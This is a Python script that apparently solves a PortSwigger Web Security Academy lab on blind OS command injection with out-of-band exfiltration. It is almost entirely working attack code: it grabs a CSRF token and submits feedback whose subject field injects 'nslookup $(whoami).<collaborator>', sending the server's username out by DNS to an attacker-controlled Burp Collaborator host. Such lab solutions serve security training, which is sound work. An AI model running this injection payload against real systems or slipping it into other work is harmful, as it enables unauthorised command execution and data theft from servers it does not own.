# python os_command_injection_solution_5.py -t https://0aaa0032043377f680b94e0f00500018.web-security-academy.net/ -b lzo0r2qz9ron6fgtyax1vu5x8oef27qw.oastify.com --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class OSCommandInjectionExploit:
    def __init__(self, target_url, burp_collaborator, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()
        self.burp_collaborator = burp_collaborator

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def exploit(self):
        get_feedback_url = self.url + '/feedback'
        res_get_feedback = self.session.get(get_feedback_url)

        csrf_token = self.extract_csrf_token(res_get_feedback.text)

        post_feedback_url = self.url + '/feedback/submit'
        post_feedback_data = {
            "csrf": csrf_token,
            "name": "test",
            "email": "test@gmail.com",
            "subject": f"test\"; nslookup $(whoami).{self.burp_collaborator} #", # Payload OS Command Injection
            "message": "test"
        }
        
        print(f"[-] Debug {post_feedback_data}")

        self.session.post(post_feedback_url, data=post_feedback_data)

        solution = input("\n[*] Enter submit solution: ")

        submit_solution_url = self.url + '/submitSolution'
        submit_solution_data = { 
            "answer": solution 
        }

        res_post_submit_solution = self.session.post(submit_solution_url, data=submit_solution_data)

        return res_post_submit_solution.json()


def main():
    parser = argparse.ArgumentParser(description="Lab: Blind OS command injection with out-of-band data exfiltration")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-b", "--burp-collaborator", required=True, help="Burp Collaborator URL (e.g. xxx.oastify.com)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = OSCommandInjectionExploit(args.target, args.burp_collaborator, args.proxy)

    results = exploit_bot.exploit()
    
    print(f"\n[*] Result exploit")
    if results["correct"]:
        print(f"\n[*] SOLVED LAB")

if __name__ == "__main__":
    main()